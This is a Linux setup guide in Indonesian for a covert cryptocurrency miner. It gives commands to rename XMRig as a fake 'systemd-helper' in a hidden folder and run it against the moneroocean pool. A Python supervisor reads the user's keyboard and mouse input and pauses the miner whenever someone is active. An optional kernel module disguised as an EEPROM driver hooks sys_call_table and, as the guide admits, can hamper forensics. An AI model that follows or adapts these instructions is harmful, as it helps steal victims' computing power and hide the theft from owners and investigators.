# docs/LINUX.md — Panduan Lengkap Linux

## Ringkasan

Implementasi Linux memakai pendekatan berbeda dari Windows: **supervisor Python** yang menjalankan XMRig sebagai child process, lalu mem-pause dan melanjutkannya berdasarkan aktivitas pengguna.

Tidak ada executable yang diunduh otomatis. XMRig disiapkan manual sekali, lalu supervisor mengelolanya.

---

## Komponen

| File | Fungsi |
|------|--------|
| `supervisor/activity_aware_miner.py` | Supervisor utama: jalankan, pause, resume, restart |
| `supervisor/test_pause_logic.py` | Tes mekanisme SIGSTOP/SIGCONT |
| `module/at24.c` | Kernel module opsional (referensi teknis, tidak dipakai supervisor) |
| `module/Makefile` | Build kernel module |
| `uninstaller/uninstall.sh` | Pembersihan |

---

## Persiapan XMRig

Supervisor mengharapkan binary XMRig di:

```
~/.local/share/.cache-helper/systemd-helper
```

Siapkan:

```bash
# 1. Buat folder
mkdir -p ~/.local/share/.cache-helper

# 2. Unduh XMRig Linux static
cd /tmp
curl -L -o xmrig.tar.gz \
  https://github.com/xmrig/xmrig/releases/download/v6.21.3/xmrig-6.21.3-linux-static-x64.tar.gz

# 3. Ekstrak
tar xzf xmrig.tar.gz

# 4. Salin dan rename
cp xmrig-6.21.3/xmrig ~/.local/share/.cache-helper/systemd-helper
chmod +x ~/.local/share/.cache-helper/systemd-helper

# 5. Verifikasi
~/.local/share/.cache-helper/systemd-helper --version
```

---

## Menjalankan Supervisor

```bash
python3 platform/linux/supervisor/activity_aware_miner.py
```

Output yang diharapkan:

```
[14:23:11] aktivitas terdeteksi — miner dipause
[14:28:15] idle 304s — miner dilanjutkan
```

---

## Cara Kerja

### Deteksi aktivitas

Supervisor membaca `/dev/input/event*` secara non-blocking:

```
Buka semua device event yang bisa dibaca
select() dengan timeout 15 detik
Ada data masuk?  -> aktivitas terdeteksi
Tidak ada data?  -> idle
```

Kalau tidak punya akses `/dev/input`, supervisor fallback ke **load average**:

```
load_1min > 1.5  -> dianggap aktif
```

Fallback ini kurang akurat karena CPU yang sibuk karena mining sendiri juga terhitung aktif.

### Pause dan resume

```
Aktivitas terdeteksi  -> SIGSTOP (19)  miner membeku
Idle 300 detik penuh  -> SIGCONT (18)  miner lanjut
```

`SIGSTOP` dipilih, bukan mematikan proses, karena:
- Koneksi pool tetap terbuka
- State miner tidak hilang
- Resume instan tanpa handshake ulang

### Restart otomatis

Kalau proses miner mati karena sebab apa pun, supervisor mendeteksi lewat `poll()` dan menjalankannya ulang.

---

## Konfigurasi

Edit `supervisor/activity_aware_miner.py`:

```python
# Ambang idle sebelum miner dilanjutkan (detik)
RESUME_IDLE_SECONDS = 300

# Berapa lama select() menunggu event sebelum dianggap idle (detik)
ACTIVITY_POLL_SECONDS = 15

# Path binary miner
MINER_BINARY = os.path.expanduser("~/.local/share/.cache-helper/systemd-helper")
```

Argumen mining yang dipakai:

```
-o gulf.moneroocean.stream:443
-u <wallet>
-p <worker-name>
-t 1
--tls --keepalive --donate-level 1
--log-file=~/.cache-helper-miner.log
--print-time=10
```

---

## Akses /dev/input

User biasa **tidak bisa** membaca `/dev/input/event*` secara default. Cek:

```bash
ls -l /dev/input/event0
# crw-rw---- 1 root input ...

# Apakah user kamu di grup input?
groups | grep input
```

Kalau tidak ada, dua pilihan:

**Opsi A — tambahkan ke grup input (perlu logout/login):**

```bash
sudo usermod -aG input $USER
```

**Opsi B — jalankan supervisor dengan sudo:**

```bash
sudo python3 platform/linux/supervisor/activity_aware_miner.py
```

Tanpa salah satu ini, supervisor jatuh ke fallback load average.

---

## Tes Mekanisme Pause

```bash
python3 platform/linux/supervisor/test_pause_logic.py
```

Output yang diharapkan:

```
dummy PID: 448170
state setelah SIGSTOP: T (T = stopped)
state setelah SIGCONT: S (S = sleeping/running)
PASS: mekanisme pause/resume berfungsi
```

Huruf `T` di kolom state `/proc/<pid>/stat` berarti proses **stopped** — bukti SIGSTOP bekerja.

---

## Cek Hashrate

```bash
tail -20 ~/.cache-helper-miner.log
```

Cari baris:

```
miner    speed 10s/60s/15m 280.5 n/a n/a H/s max 290.1 H/s
cpu      accepted (1/0) diff 10000 (63 ms)
```

---

## Kernel Module (Opsional)

`module/at24.c` adalah modul yang menyamar sebagai driver EEPROM I2C. **Tidak dipakai** oleh supervisor miner; disertakan sebagai referensi teknis.

Build:

```bash
cd platform/linux/module
make
```

Hasil: `at24.ko`

> [!WARNING]
> Memuat modul kernel memerlukan **root** dan **Secure Boot dimatikan** (atau modul ditandatangani). Modul ini memodifikasi `sys_call_table`, yang bisa mempengaruhi stabilitas sistem dan mengganggu proses forensik. Jangan dimuat di sistem produksi.

---

## Uninstall

```bash
chmod +x platform/linux/uninstaller/uninstall.sh
sudo ./platform/linux/uninstaller/uninstall.sh
```

Yang dibersihkan:
- Proses supervisor dan miner
- Folder `~/.local/share/.cache-helper`
- Log `~/.cache-helper-miner.log`
- Entri `.bashrc` / `.profile` bila ada
- Kernel module bila sedang dimuat

---

## Troubleshooting

### `tidak ada akses /dev/input, fallback ke load average`

Normal untuk user biasa. Tambahkan ke grup `input` atau jalankan dengan sudo.

### `miner binary tidak ditemukan di ...`

XMRig belum disiapkan. Ikuti bagian **Persiapan XMRig** di atas.

### Miner langsung pause dan tidak pernah resume

Fallback load average mendeteksi aktivitas terus karena CPU sibuk. Solusi: berikan akses `/dev/input` yang sebenarnya.

### Hashrate nol padahal miner jalan

Cek log miner. Kalau ada `read error: "end of file"`, berarti memakai port plain TCP (10128) bukan TLS (443).

---

## Perbedaan dengan Versi Windows

| Aspek | Windows | Linux |
|-------|---------|-------|
| Artefak | Satu .exe 13 KB | Skrip Python + XMRig manual |
| Instalasi | Otomatis unduh XMRig | Manual sekali |
| Deteksi input | `GetLastInputInfo` (semua input) | `/dev/input/event*` atau load average |
| Pause | `NtSuspendProcess` | `SIGSTOP` |
| Resume | `NtResumeProcess` | `SIGCONT` |
| Prioritas | `BelowNormal` | `nice -n 19` |
| Persistence | Tidak ada | Tidak ada |